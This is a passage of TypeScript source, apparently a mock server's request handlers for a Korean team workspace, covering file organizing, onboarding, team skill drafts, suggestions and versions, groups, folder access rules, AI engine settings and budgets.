        const n = this.files.get(m.from)
        if (!n || n.type !== 'file' || !m.from.startsWith('shared/') || !job.plan.rows.some((r) => r.path === m.from)) { failed.push(m.from); continue }
        const dir = `shared/${m.folder}`
        if (!this.files.has(dir)) this.files.set(dir, { type: 'folder', mtime: now() })
        let to = `${dir}/${m.from.slice(m.from.lastIndexOf('/') + 1)}`
        if (to === m.from) continue
        if (this.files.has(to)) to = this.freePath(to)
        this.files.delete(m.from)
        this.files.set(to, n)
        moved.push({ from: m.from, to })
      }
      // the folders the moves emptied (not shared/ itself)
      for (const [p, v] of [...this.files.entries()].sort((a, b) => b[0].length - a[0].length)) {
        if (v.type === 'folder' && p.startsWith('shared/') && moved.some((x) => x.from.startsWith(p + '/')) && ![...this.files.keys()].some((k) => k.startsWith(p + '/'))) this.files.delete(p)
      }
      if (moved.length) this.filesOrganized = true
      job.applied = { moved, failed }
      return job.applied
    },
    // the step's upload run landed a file (server/src/onboarding/team-files.ts, short): 팀 파일 done, once, for a file
    // in a group's folder
    teamFilesLanded: (c) => {
      if (c.user.role === 'member') fail('forbidden', 403)
      const path = c.body.path as string
      const p = this.welcome
      if (!p || p.steps.files === 'done' || !(path.startsWith('groups/') || path.startsWith('shared/')) || this.files.get(path)?.type !== 'file') return { recorded: false }
      p.steps.files = 'done'
      this.welcome = this.welcomeSaved(p, now())
      return { recorded: true }
    },
    // the one suggestion under a result (server/src/onboarding/suggestions.ts): none unless a test sets one
    // (/__test/result-suggestion); closing one keeps it closed
    // a team skill from the lead's answer (server/src/onboarding/skill-draft.ts, short): a draft chat of the caller,
    // running for its first read, then a card made from the source answer's files (meeting notes: "주간회의 할 일", the
    // notes folder and "the latest", the choice 내 할 일 / 사람별); sharing writes the skill as the caller
    startSkillDraft: (c) => {
      // (the mock's chats carry no owner: every chat is the signed-in person's)
      if (!this.chats.some((x) => x.id === c.body.chatId)) fail('not_found', 404)
      const had = [...this.skillDrafts].find(([, d]) => d.sourceChatId === c.body.chatId && d.userId === c.user.id && !d.saved)
      if (had) return { status: 201, body: { draftChatId: had[0] } }
      const id = uuidv7()
      this.skillDrafts.set(id, { userId: c.user.id, sourceChatId: c.body.chatId, reads: 0, saved: null })
      return { status: 201, body: { draftChatId: id } }
    },
    // a team skill from a form (server/src/onboarding/skill-draft.ts startFormSkillDraft, short): owners and admins, a
    // Hangul, Excel or Word file in the team folder, not one named for a company; the same form again: its draft
    startFormSkillDraft: (c) => {
      if (c.user.role === 'member') fail('forbidden', 403)
      const path = c.body.path as string
      if (!formSkillType(path)) fail('validation', 400)
      if (this.files.get(path)?.type !== 'file') fail('not_found', 404)
      // the forms folder only (the server also takes a form its plan just put elsewhere)
      if (!/^shared\/(양식|templates|templat|テンプレート|plantillas)\/[^/]+$/i.test(path)) fail('validation', 400)
      if (/㈜|\(주\)|주식회사/.test(path)) fail('conflict', 409)
      this.formSkillCalls.push(path)
      const had = [...this.skillDrafts].find(([, d]) => d.form === path && d.userId === c.user.id && !d.saved)
      if (had) return { status: 201, body: { draftChatId: had[0] } }
      const id = uuidv7()
      this.skillDrafts.set(id, { userId: c.user.id, sourceChatId: '', reads: 0, saved: null, form: path })
      return { status: 201, body: { draftChatId: id } }
    },
    getSkillDraft: (c) => {
      const d = this.skillDrafts.get(c.params.chatId)
      if (!d || d.userId !== c.user.id) fail('not_found', 404)
      const saved = d!.saved ? { path: d!.saved, name: d!.saved.split('/').at(-2)!, title: this.skillsFor(c.user).find((x) => x.path === d!.saved)?.title ?? '' } : null
      if (++d!.reads < 2) return { status: 'running', draft: null, problem: null, saved }
      return { status: 'done', draft: d!.form ? this.formSkillCard(d!.form) : this.skillCard(d!.sourceChatId), problem: null, saved }
    },
    saveSkillDraft: (c) => {
      const d = this.skillDrafts.get(c.params.chatId)
      if (!d || d.userId !== c.user.id) fail('not_found', 404)
      if (d!.saved) return { path: d!.saved, name: d!.saved.split('/').at(-2)!, title: c.body.title }
      const card = d!.form ? this.formSkillCard(d!.form) : this.skillCard(d!.sourceChatId)
      const name = d!.form ? `form-${[...this.skillDrafts.values()].filter((x) => x.saved).length + 1}` : card.inputs.length ? 'juganhoeui-hal-il' : 'gyeonjeokseo-sseugi'
      const rel = `skills/general/${name}/SKILL.md`
      for (const dir of ['skills', 'skills/general', `skills/general/${name}`]) this.files.set(dir, this.files.get(dir) ?? { type: 'folder', mtime: now() })
      const inputs = card.inputs.length ? `  inputs: |\n    ${JSON.stringify(card.inputs)}\n` : ''
      this.putFile(rel, `---\nname: ${name}\ndescription: "${c.body.title} — ${card.description}"\nmetadata:\n  title: "${c.body.title}"\n${inputs}${card.recurring ? '  recurring: weekly\n' : ''}---\n# ${c.body.title}\n`)
      d!.saved = rel
      return { path: rel, name, title: c.body.title }
    },
    getResultSuggestion: () => ({ suggestion: this.resultSuggestion && !this.closedSuggestions.has(this.resultSuggestion.key) ? this.resultSuggestion : null }),
    dismissSuggestion: (c) => { this.closedSuggestions.add((c.body as { key: string }).key) },
    // onboarding G: no 7-day team goal card unless a test sets one (/__test/team-goal); Home then shows the owner checklist
    getTeamGoal: () => ({ goal: this.teamGoal }),
    // members as the server counts them (group_members): those the group lists and those whose groups name it
    listGroups:() => ({ items: this.groups.map((g) => ({ ...g, folder: this.files.get(`groups/${g.name}`)?.type === 'folder' ? `groups/${g.name}` : null, memberIds: [...new Set([...g.memberIds, ...this.users.filter((u) => u.groupIds.includes(g.id)).map((u) => u.id)])] })) }),
    createGroup: (c) => {
      const g: Group = { id: uuidv7(), name: c.body.name, description: c.body.description ?? null, memberIds: c.body.memberIds ?? [] }
      this.groups.push(g)
      // like the server: groups/<name>/ with "this group writes", tied to the group (Folder.groupId)
      const f: Folder = { id: uuidv7(), path: `groups/${g.name}`, exists: true, createdAt: now(), rules: [], groupId: g.id }
      f.rules = [{ id: uuidv7(), folderId: f.id, subjectType: 'group', subjectId: g.id, access: 'write', updatedBy: { id: c.user.id, name: c.user.name }, updatedAt: now() }]
      this.folders.push(f)
      this.files.set('groups', { type: 'folder', mtime: now() })
      this.files.set(f.path, { type: 'folder', mtime: now() })
      return { status: 201, body: g }
    },
    updateGroup: (c) => Object.assign(this.groups.find((g) => g.id === c.params.id) ?? fail('not_found', 404), Object.fromEntries(Object.entries(c.body).filter(([, v]) => v !== undefined))),
    deleteGroup: (c) => {
      this.groups = this.groups.filter((g) => g.id !== c.params.id)
      this.dropAssignee('group', c.params.id)
      // its rules go; its folder row stays, no longer a group's (the server's deleteGroup)
      for (const f of this.folders) {
        f.rules = f.rules.filter((r) => !(r.subjectType === 'group' && r.subjectId === c.params.id))
        if (f.groupId === c.params.id) f.groupId = null
      }
      return undefined
    },
    // like the server (admin/folder-keep.ts, the mock's names are case-sensitive): rows parked with a trashed folder are
    // not listed, and each row says why the API keeps it
    listFolders: () => ({ items: [...this.folders, ...this.projectRuleRows()].filter((f) => !isParkedRow(f.path)).map((f) => ({ ...f, exists: f.path === '' || this.files.get(f.path)?.type === 'folder', keep: folderKeep(f.path, f.groupId ?? null, false), hidden: shownSegs(f.path) === null, rulesHash: rulesHash(f.rules, !!f.limited), limited: !!f.limited })) }),
    // ---- team skills ----
    listSkillManagers: () => this.skillManagersResponse(),
    setSkillManager: (c) => {
      const { subjectType, subjectId, enabled } = c.body as { subjectType: 'user' | 'group'; subjectId: string; enabled: boolean }
      const p = (c.body.path as string) ?? 'skills'
      const u = this.users.find((x) => x.id === subjectId)
      if (subjectType === 'user' && (!u || u.role !== 'member')) fail('validation', 400, '팀장·관리자는 항상 팀 스킬을 관리해요.')
      if (!(p === 'skills' || p.startsWith('skills/'))) fail('validation', 400, 'skills/ 안의 볼 수 있는 폴더를 골라 주세요.')
      if (enabled && !this.files.has(p)) this.files.set(p, { type: 'folder', mtime: now() })
      // the same rule Admin > 폴더 권한 shows
      let f = this.folders.find((x) => x.path === p)
      if (!f && enabled) {
        f = { id: uuidv7(), path: p, exists: true, createdAt: now(), rules: [{ id: uuidv7(), folderId: '', subjectType: 'everyone', subjectId: null, access: 'read', updatedBy: null, updatedAt: now() }] }
        f.rules[0]!.folderId = f.id
        this.folders.push(f)
      }
      if (f) {
        f.rules = f.rules.filter((r) => !(r.subjectType === subjectType && r.subjectId === subjectId))
        if (enabled) f.rules.push({ id: uuidv7(), folderId: f.id, subjectType, subjectId, access: 'write', updatedBy: { id: c.user.id, name: c.user.name }, updatedAt: now() })
        // like the server: skills/ keeps a rule ("admins: write", which changes nobody's access)
        if (!f.rules.length && p === 'skills') f.rules.push({ id: uuidv7(), folderId: f.id, subjectType: 'role', subjectId: 'admin', access: 'write', updatedBy: { id: c.user.id, name: c.user.name }, updatedAt: now() })
      }
      return this.skillManagersResponse()
    },
    listSkillChanges: () => ({ items: this.skillChanges, nextCursor: null }),
    skillsOverview: (c) => ({
      managedFolders: this.managed(c.user),
      // like the server: the team's skills/ and the person's groups' skills folders, each group by its name
      suggestFolders: ['skills', 'skills/재무', ...this.groupSkillRoots(c.user).map((g) => g.root)],
      suggestGroups: Object.fromEntries(this.groupSkillRoots(c.user).map((g) => [g.root, { id: g.id, name: g.name }])),
      pendingReview: this.suggestions.filter((s) => s.status === 'pending' && this.manages(c.user, s.targetFolder)).length,
      myPending: this.suggestions.filter((s) => s.status === 'pending' && s.suggester.id === c.user.id).length,
      // open share proposals others made to the person's groups (docs/DECISIONS.md "Group skills")
      sharesToReview: (() => {
        const st = (this as unknown as { skillShareState?: { gen: number; rows: { share: { status: string }; owner: string; group: string | null }[] } }).skillShareState
        const mineGroups = new Set(this.groupSkillRoots(c.user).map((g) => g.id))
        return st?.gen === this.generation ? st.rows.filter((r) => r.owner !== c.user.id && r.group !== null && mineGroups.has(r.group) && (r.share.status === 'checking' || r.share.status === 'ready')).length : 0
      })(),
      ...(this.aiList ? { aiList: this.aiList } : {}),
    }),
    listSkillSuggestions: (c) => ({
      items: this.suggestions.filter((s) => (c.query.scope === 'review' ? this.manages(c.user, s.targetFolder) : s.suggester.id === c.user.id)).map((s) => this.suggestionFor(s, c.user)),
      nextCursor: null,
    }),
    getSkillSuggestion: (c) => {
      const s = this.suggestions.find((x) => x.id === c.params.id)
      if (!s || !(s.suggester.id === c.user.id || this.manages(c.user, s.targetFolder))) fail('not_found', 404)
      return this.suggestionFor(s!, c.user)
    },
    createSkillSuggestion: (c) => {
      const src = c.body.source as { kind: 'message'; chatId: string; messageId: string } | { kind: 'file'; path: string }
      if (src.kind === 'message' && !this.messages.some((m) => m.id === src.messageId && m.chatId === src.chatId && this.chats.some((ch) => ch.id === src.chatId))) fail('not_found', 404)
      if (src.kind === 'file' && !src.path.startsWith(`users/${c.user.id}/`)) fail('not_found', 404)
      const s: SkillSuggestion = {
        id: uuidv7(), status: 'pending', targetFolder: c.body.targetFolder ?? 'skills', name: c.body.name, description: c.body.description ?? '', content: c.body.content,
        source: { kind: src.kind, path: src.kind === 'file' ? src.path : null }, suggester: { id: c.user.id, name: c.user.name }, reviewer: null, reviewNote: null, resultPath: null,
        createdAt: now(), reviewedAt: null, canReview: false,
      }
      this.suggestions.unshift(s)
      this.publish({ type: 'notice', data: { level: 'info', code: 'skill_suggested', message: `${c.user.name} 님이 스킬을 제안했어요: ${s.name} → ${['팀 스킬', ...s.targetFolder.split('/').slice(1)].join(' › ')}`, link: `/skills?review=${s.id}` } })
      return { status: 201, body: this.suggestionFor(s, c.user) }
    },
    approveSkillSuggestion: (c) => {
      const s = this.suggestions.find((x) => x.id === c.params.id)
      if (!s || !(s.suggester.id === c.user.id || this.manages(c.user, s.targetFolder))) fail('not_found', 404)
      if (!this.manages(c.user, s!.targetFolder) || !this.manages(c.user, c.body.targetFolder)) fail('forbidden', 403, '이 폴더의 팀 스킬을 관리할 권한이 없어요.')
      if (s!.status !== 'pending') fail('conflict', 409, '이미 처리된 제안이에요.')
      const proposed = (s as SkillSuggestion & { proposed?: Map<string, string> }).proposed
      if (s!.edit && proposed) {
        // an edit: its files over the skill, one version that credits the suggester
        this.writeSkillFiles(s!.edit.skill.path, proposed)
        this.addSkillVersion(s!.edit.skill.path, c.user, { noteSource: 'suggestion', note: s!.description, suggestion: { id: s!.id, suggester: s!.suggester } })
        Object.assign(s!, { status: 'approved', reviewer: { id: c.user.id, name: c.user.name }, reviewedAt: now(), resultPath: s!.edit.skill.path })
        this.publish({ type: 'notice', data: { level: 'info', code: 'skill_suggestion_reviewed', message: `제안한 스킬 수정이 반영됐어요: ${s!.name}`, link: `/skills?mine=${s!.id}` } })
        return this.suggestionFor(s!, c.user)
      }
      const file = `${c.body.targetFolder}/${(c.body.fileName ?? c.body.name).trim().replace(/\s+/g, '-')}.md`
      this.putFile(file, `---\nname: ${JSON.stringify(c.body.name)}\ndescription: ${JSON.stringify(c.body.description ?? '')}\n---\n${c.body.content}`)
      Object.assign(s!, { status: 'approved', reviewer: { id: c.user.id, name: c.user.name }, reviewedAt: now(), resultPath: file, targetFolder: c.body.targetFolder, name: c.body.name, description: c.body.description, content: c.body.content })
      this.skillChange({ id: uuidv7(), at: now(), actor: { id: c.user.id, name: c.user.name }, path: file, change: 'create', from: null, byAi: false, kind: 'skill' })
      this.publish({ type: 'notice', data: { level: 'info', code: 'skill_suggestion_reviewed', message: `제안한 스킬이 등록됐어요: ${s!.name} (${file})`, link: `/skills?mine=${s!.id}` } })
      return this.suggestionFor(s!, c.user)
    },
    // edits and versions of a skill (server/src/skills/versions.ts and suggestions.ts, short)
    skillVersions: (c) => {
      const path = c.query.path as string
      if (this.access(path, c.user) === 'none' || !this.skillFilesNow(path).size) fail('not_found', 404)
      const v = this.skillVersionsOf(path)
      const name = path.endsWith('/SKILL.md') ? path.split('/').slice(-2)[0]! : path.slice(path.lastIndexOf('/') + 1, -3)
      const title = this.skillsFor(c.user, true, { projects: true }).find((x) => x.path === path)?.title ?? name
      return { path, name, title, items: [...v].reverse().map((r) => this.skillVersionOut(path, r)), canChange: this.skillCanChange(c.user, path) }
    },
    skillVersionDiff: (c) => {
      const path = c.query.path as string
      const v = this.skillVersionsOf(path)
      const n = Number(c.query.number)
      const r = v.find((x) => x.number === n)
      if (!r) fail('not_found', 404)
      const prev = v.find((x) => x.number === n - 1)?.files ?? new Map<string, string>()
      const files = [...new Set([...r!.files.keys(), ...prev.keys()])].filter((p) => r!.files.get(p) !== prev.get(p)).map((p) => {
        const a = (prev.get(p) ?? '').split('\n'), b = (r!.files.get(p) ?? '').split('\n')
        return { path: p, change: !prev.has(p) ? 'added' as const : !r!.files.has(p) ? 'removed' as const : 'changed' as const, diff: ['@@ -1 +1 @@', ...a.filter((l) => !b.includes(l)).map((l) => '-' + l), ...b.filter((l) => !a.includes(l)).map((l) => '+' + l)].join('\n'), added: b.filter((l) => !a.includes(l)).length, removed: a.filter((l) => !b.includes(l)).length, truncated: false }
      })
      return { number: n, against: n > 1 ? n - 1 : null, files }
    },
    setSkillVersionNote: (c) => {
      const path = c.body.path as string
      if (!this.skillCanChange(c.user, path)) fail('forbidden', 403)
      const r = this.skillVersionsOf(path).find((x) => x.number === c.body.number)
      if (!r) fail('not_found', 404)
      Object.assign(r!, { note: c.body.note, noteSource: 'person', actor: r!.actor })
      return { ...this.skillVersionOut(path, r!), noteBy: { id: c.user.id, name: c.user.name } }
    },
    restoreSkillVersion: (c) => {
      const path = c.body.path as string
      if (!this.skillCanChange(c.user, path)) fail('forbidden', 403)
      const r = this.skillVersionsOf(path).find((x) => x.number === c.body.number)
      if (!r) fail('not_found', 404)
      this.writeSkillFiles(path, r!.files)
      return this.skillVersionOut(path, this.addSkillVersion(path, c.user, { noteSource: 'restore', restoredFrom: r!.number }))
    },
    skillEditDraft: (c) => {
      const path = c.query.path as string
      if (this.access(path, c.user) === 'none' || !this.skillFilesNow(path).size) fail('not_found', 404)
      const v = this.skillVersionsOf(path)
      const name = path.endsWith('/SKILL.md') ? path.split('/').slice(-2)[0]! : path.slice(path.lastIndexOf('/') + 1, -3)
      const canChange = this.skillCanChange(c.user, path), canSuggest = c.user.role !== 'guest' && !path.startsWith('projects/')
      // who reviews a suggestion (server/src/skills/suggestions.ts reviewersOf): the active owner and admins but the
      // caller, by name: two named and how many more
      const staff = this.users.filter((u) => (u.role === 'owner' || u.role === 'admin') && u.status === 'active' && u.id !== c.user.id).map((u) => u.name).sort((a, b) => a.localeCompare(b))
      return { path, name, title: this.skillsFor(c.user, true, { projects: true }).find((x) => x.path === path)?.title ?? name, version: v.at(-1)?.number ?? null, files: [...this.skillFilesNow(path)].map(([p, t]) => ({ path: p, bytes: enc.encode(t).length, text: t })), canChange, canSuggest, ...(!canChange && canSuggest ? { reviewers: { names: staff.slice(0, 2), more: Math.max(0, staff.length - 2) } } : {}) }
    },
    saveSkillEdit: (c) => {
      const path = c.body.path as string
      if (!this.skillCanChange(c.user, path)) fail('forbidden', 403, '이 스킬을 바꿀 권한이 없어요.')
      const cur = this.skillVersionsOf(path).at(-1)?.number ?? null
      if (c.body.baseVersion !== null && cur !== null && c.body.baseVersion !== cur) fail('conflict', 409, '그사이 다른 사람이 이 스킬을 바꿨어요. 다시 열어 새 내용에서 고쳐 주세요.')
      this.writeSkillFiles(path, (c.body.files as { path: string; text: string }[]).map((f) => [f.path, f.text]))
      return this.skillVersionOut(path, this.addSkillVersion(path, c.user, { note: c.body.note }))
    },
    suggestSkillEdit: (c) => {
      const path = c.body.path as string
      if (c.user.role === 'guest') fail('forbidden', 403)
      if (this.access(path, c.user) === 'none') fail('not_found', 404)
      const name = path.endsWith('/SKILL.md') ? path.split('/').slice(-2)[0]! : path.slice(path.lastIndexOf('/') + 1, -3)
      const home = (path.endsWith('/SKILL.md') ? path.slice(0, -'/SKILL.md'.length) : path).replace(/\/[^/]+$/, '')
      const s = {
        id: uuidv7(), status: 'pending', targetFolder: home, name, description: c.body.note, content: '', source: { kind: 'edit', path }, suggester: { id: c.user.id, name: c.user.name }, reviewer: null, reviewNote: null, resultPath: null,
        createdAt: now(), reviewedAt: null, canReview: false,
        edit: { skill: { path, name, title: this.skillsFor(c.user, true, { projects: true }).find((x) => x.path === path)?.title ?? name }, baseVersion: c.body.baseVersion ?? this.skillVersionsOf(path).at(-1)?.number ?? null, currentVersion: null, stale: false, gone: false, files: [] },
        proposed: new Map((c.body.files as { path: string; text: string }[]).map((f) => [f.path, f.text])),
      } as SkillSuggestion & { proposed: Map<string, string> }
      this.suggestions.unshift(s)
      this.publish({ type: 'notice', data: { level: 'info', code: 'skill_suggested', message: `${c.user.name} 님이 스킬 수정을 제안했어요: ${name}`, link: `/skills?review=${s.id}` } })
      return { status: 201, body: this.suggestionFor(s, c.user) }
    },
    suggestionAsEdit: (c) => {
      const s = this.suggestions.find((x) => x.id === c.params.id) as (SkillSuggestion & { proposed?: Map<string, string> }) | undefined
      if (!s || !this.manages(c.user, s.targetFolder)) fail('not_found', 404)
      const path = c.body.path as string
      const now0 = this.skillFilesNow(path)
      const main = path.endsWith('/SKILL.md') ? 'SKILL.md' : path.slice(path.lastIndexOf('/') + 1)
      const head = /^---\n[\s\S]*?\n---\n/.exec(now0.get(main) ?? '')?.[0] ?? ''
      const name = path.endsWith('/SKILL.md') ? path.split('/').slice(-2)[0]! : path.slice(path.lastIndexOf('/') + 1, -3)
      Object.assign(s!, { source: { kind: 'edit', path }, targetFolder: (path.endsWith('/SKILL.md') ? path.slice(0, -'/SKILL.md'.length) : path).replace(/\/[^/]+$/, ''), name, folder: undefined,
        edit: { skill: { path, name, title: name }, baseVersion: this.skillVersionsOf(path).at(-1)?.number ?? null, currentVersion: null, stale: false, gone: false, files: [] },
        proposed: new Map([[main, `${head}${s!.content}`]]) })
      return this.suggestionFor(s!, c.user)
    },
    rejectSkillSuggestion: (c) => {
      const s = this.suggestions.find((x) => x.id === c.params.id)
      if (!s || !(s.suggester.id === c.user.id || this.manages(c.user, s.targetFolder))) fail('not_found', 404)
      if (!this.manages(c.user, s!.targetFolder)) fail('forbidden', 403)
      if (s!.status !== 'pending') fail('conflict', 409)
      Object.assign(s!, { status: 'rejected', reviewer: { id: c.user.id, name: c.user.name }, reviewedAt: now(), reviewNote: c.body.note || null })
      this.publish({ type: 'notice', data: { level: 'info', code: 'skill_suggestion_reviewed', message: `제안한 스킬이 거절됐어요: ${s!.name}`, link: `/skills?mine=${s!.id}` } })
      return this.suggestionFor(s!, c.user)
    },
    createFolder: (c) => {
      this.notInProject(c.body.path, c.user.locale)
      this.onlyGrants(c.body.rules ?? [], c.user.locale)
      if (isTeamDefaultFolder(c.body.path, false) && !c.body.rules?.length && !c.body.limited) fail('validation', 400, serverMsg('teamFolderKeepsRules', c.user.locale), { 'body.rules': 'shared/ and skills/ keep at least one rule' })
      // like the server: rules made there meanwhile (the hash the editor started from is not the rules' now)
      if (c.body.expectedHash !== undefined && c.body.expectedHash !== rulesHash(this.folders.find((f) => f.path === c.body.path)?.rules ?? [], !!this.folders.find((f) => f.path === c.body.path)?.limited)) throw new Fail('conflict', 409, serverMsg('rulesChanged', c.user.locale), undefined, { reason: 'rules_changed' })
      // like the server: a row with rules made meanwhile is said as such (a screen that read the folder list before it)
      const had = this.folders.find((x) => x.path === c.body.path && !isParkedRow(x.path))
      if (had?.rules.length) throw new Fail('conflict', 409, serverMsg('folderExists', c.user.locale), undefined, { reason: 'folder_exists' })
      if (had) this.folders = this.folders.filter((x) => x !== had)
      // like the server (create defaults to true): the folder and those above it are made
      if (c.body.create !== false) for (let i = 1, parts = String(c.body.path).split('/'); c.body.path && i <= parts.length; i++) { const d = parts.slice(0, i).join('/'); if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() }) }
      const f: Folder = { id: uuidv7(), path: c.body.path, exists: c.body.path === '' || this.files.get(c.body.path)?.type === 'folder', createdAt: now(), rules: [], limited: !!c.body.limited }
      f.rules = (c.body.rules ?? []).map((r: Json) => ({ id: uuidv7(), folderId: f.id, subjectType: r.subjectType, subjectId: r.subjectId ?? null, access: r.access, updatedBy: { id: c.user.id, name: c.user.name }, updatedAt: now() }))
      this.folders.push(f)
      return { status: 201, body: { ...f, rulesHash: rulesHash(f.rules, !!f.limited) } }
    },
    putFolderRules: (c) => {
      const f = this.folders.find((x) => x.id === c.params.id && !isParkedRow(x.path)) ?? fail('not_found', 404)
      this.notInProject(f.path, c.user.locale, 'params.id')
      this.onlyGrants(c.body.rules, c.user.locale)
      const limited = c.body.limited ?? !!f.limited
      if (isTeamDefaultFolder(f.path, false) && !c.body.rules.length && !limited) fail('validation', 400, serverMsg('teamFolderKeepsRules', c.user.locale), { 'body.rules': 'shared/ and skills/ keep at least one rule' })
      // like the server: another admin changed the rules since the editor read them
      if (c.body.expectedHash !== undefined && c.body.expectedHash !== rulesHash(f.rules, !!f.limited)) throw new Fail('conflict', 409, serverMsg('rulesChanged', c.user.locale), undefined, { reason: 'rules_changed' })
      f.rules = c.body.rules.map((r: Json) => ({ id: uuidv7(), folderId: f.id, subjectType: r.subjectType, subjectId: r.subjectId ?? null, access: r.access, updatedBy: { id: c.user.id, name: c.user.name }, updatedAt: now() }))
      f.limited = limited
      return { ...f, exists: f.path === '' || this.files.get(f.path)?.type === 'folder', keep: folderKeep(f.path, f.groupId ?? null, false), hidden: shownSegs(f.path) === null, rulesHash: rulesHash(f.rules, limited) }
    },
    deleteFolder: (c) => {
      const f = this.folders.find((x) => x.id === c.params.id && !isParkedRow(x.path)) ?? fail('not_found', 404)
      this.notInProject(f.path, c.user.locale, 'params.id')
      // the server refuses these at the admin API (routes/admin.ts): shared/ and skills/, and a group's folder
      const keep = folderKeep(f.path, f.groupId ?? null, false)
      if (keep === 'team') fail('conflict', 409, serverMsg('teamFolderKeepsRules', c.user.locale))
      if (keep === 'group') fail('conflict', 409, serverMsg('groupFolderKeepsRow', c.user.locale))
      this.folders = this.folders.filter((x) => x.id !== f.id)
      return undefined
    },
    // the one-time notice after the P2 conversion and the group-change check: the mock never converts and writes no
    // conversion origins, so there is nothing to say
    folderAccessNotice: () => ({ notice: null }),
    dismissFolderAccessNotice: () => undefined,
    originCheck: () => ({ kept: [] }),
    explainFolderAccess: (c) => this.explainFolder(c.query),
    explainPersonAccess: (c) => {
      const u = this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      return this.explainPerson({ user: u, role: u.role, groupIds: u.groupIds }, { prefix: c.query.prefix, cursor: c.query.cursor, limit: c.query.limit ? Number(c.query.limit) : undefined })
    },
    explainAccessTree: (c) => this.explainTree(c.query),
    previewFolderEdit: (c) => {
      this.notInProject(c.body.path, c.user.locale)
      this.onlyGrants(c.body.rules, c.user.locale)
      return this.explainEdit(c.body, c.user.locale)
    },
    explainNewPersonAccess: (c) => {
      if ((c.body.groupIds as string[]).some((g) => !this.groups.some((x) => x.id === g))) fail('validation', 400, '없는 부서가 들어 있어요.', { 'body.groupIds': 'unknown group' })
      return this.explainPerson({ user: null, role: c.body.role, groupIds: [...new Set(c.body.groupIds as string[])] }, c.body)
    },
    previewRules: (c) => (c.body.changes.forEach((ch: Json, i: number) => this.notInProject(ch.path, c.user.locale, `body.changes.${i}.path`)), {
      folders: c.body.changes.map((ch: Json) => ({ path: ch.path, users: this.users.map((u) => ({ user: { id: u.id, name: u.name }, role: u.role, before: u.role === 'owner' ? 'write' : 'none', after: u.role === 'owner' ? 'write' : (ch.rules as Json[]).some((r) => r.subjectType === 'everyone') ? 'read' : 'none' })) })),
      losing: [{ user: { id: 'bob', name: 'Bob' }, paths: [c.body.changes[0].path], chatsReset: 2 }],
    }),
    engines: () => this.enginesResponse(),
    updateEngines: (c) => {
      if (c.body.defaultEngine) this.settings.defaultEngine = c.body.defaultEngine
      if (c.body.defaultModel !== undefined) this.settings.defaultModel = c.body.defaultModel
      if (c.body.defaultEffort !== undefined) this.settings.defaultEffort = c.body.defaultEffort
      if (c.body.concurrency) this.settings.concurrency = c.body.concurrency
      if (c.body.enabled?.codex !== undefined) this.codexEnabled = c.body.enabled.codex
      if (c.body.enabled?.api !== undefined) this.apiEngineEnabled = c.body.enabled.api
      if (c.body.limitFallback === true && !this.codexEnabled) fail('conflict', 409, "Codex가 꺼져 있어 '다른 AI로 대신 답하기'를 켤 수 없어요.")
      if (c.body.limitFallback !== undefined) this.limitFallback = c.body.limitFallback
      if (!this.codexEnabled) this.limitFallback = false
      if (c.body.memberChoice) this.memberChoice = c.body.memberChoice
      this.publish({ type: 'notice', data: { level: 'info', code: 'engine_choice_changed', message: '' } })
      return this.enginesResponse()
    },
    checkEngine: (c) => this.enginesResponse().engines.find((e) => e.id === c.params.id) ?? fail('not_found', 404),
    // the team's API engine: not set up (like a fresh server)
    getApiEngine: () => ({ baseUrl: null, model: null, label: null, hasKey: false }),
    putApiEngine: (c) => c.body.password !== this.passwords.get(c.user.username) ? fail('forbidden', 403, '비밀번호가 맞지 않아요.', { 'body.password': 'wrong password' }) : ({ baseUrl: c.body.baseUrl, model: c.body.model, label: c.body.label ?? null, hasKey: !!c.body.key }),
    listBudgets: () => ({ items: this.budgets }),
    createBudget: (c) => {
      const b: Budget = { id: uuidv7(), subjectType: c.body.subjectType, subjectId: c.body.subjectId, period: c.body.period, limitUsd: c.body.limitUsd, limitTokens: c.body.limitTokens ?? null, action: c.body.action, usedUsd: 0, usedTokens: 1234 }
      this.budgets.push(b)
      return { status: 201, body: b }
    },
    updateBudget: (c) => Object.assign(this.budgets.find((b) => b.id === c.params.id) ?? fail('not_found', 404), c.body),
    deleteBudget: (c) => {
      this.budgets = this.budgets.filter((b) => b.id !== c.params.id)
      return undefined
    },
    settings: () => ({ ...this.settings, speechProvider: this.speechNow() }),
    // like server/src/auth/google-login-admin.ts: whether this server has a Google client (here or elsewhere), never which
    googleSignInAdminStatus: () => (this.googleLogin.client !== null ? { client: true, via: this.googleLogin.via, tryable: this.googleLogin.client === 'here' } : { client: false, reason: this.googleLogin.reason, tryable: false }),
    // Admin › Sign-in methods' "Try it" (server/src/auth/google-login.ts startGoogleTry): a connect flow whose next is the page
    // before a domain list is saved (server/src/auth/google-login-admin.ts googleDomainLockouts): set by /__test/google-login lockedOut
    checkGoogleSignInDomains: (c) => ({ lockedOut: c.body.domains.length ? this.googleLogin.lockedOut : 0 }),
    tryGoogleSignIn: (c) => {
      if (this.googleLogin.client !== 'here') fail('unavailable', 503, serverMsg('googleSignInOff', this.localeOf(c.req)))
      return this.googleStart(c.req, 'connect', { userId: c.user.id, session: this.sessionTokenOf(c.req) }, '/admin/sign-in')
    },
    // SpeechKeyStatus.hosted (0.2.17): the hosting service's free hours; none on this mock server
    speechKey: () => ({ ...this.speechKey, hosted: null }),
    speechHost: () => this.speechHost,
    setSpeechKey: (c) => {
      this.speechKey = c.body.sealed ? { set: true, hint: 'mock', updatedAt: now() } : { set: false, hint: null, updatedAt: null }
      return { ...this.speechKey, hosted: null }
    },
    updateSettings: (c) => {
      // like server/src/routes/admin.ts: the team name, retention periods and update channel are the owner's
      if (c.user.role !== 'owner' && (['teamName', ...OWNER_ONLY_SETTINGS] as const).some((k) => c.body[k] !== undefined && c.body[k] !== this.settings[k])) fail('forbidden', 403, 'Only the team owner can change this.')
      const before = this.settings.defaultLocale
      const policyBefore = this.settings.browserAllowAll
      const chatBefore = this.settings.teamChat
      const webBefore = this.webTeam()
      // like server/src/admin/settings.ts: a new speech provider starts "Turn video sound into text" from its default
      const providerChanged = c.body.speechProvider !== undefined && c.body.speechProvider !== this.speechNow()
      if (c.body.speechProvider !== undefined) this.speechChosen = true
      Object.assign(this.settings, c.body)
      // like server/src/admin/settings.ts: team picks are stored clean (known ids, each once)
      if (c.body.recommendedTools) this.settings.recommendedTools = cleanRecommended(c.body.recommendedTools)
      if (providerChanged && c.body.aiMediaTranscripts === undefined) this.settings.aiMediaTranscripts = null
      this.syncLocales()
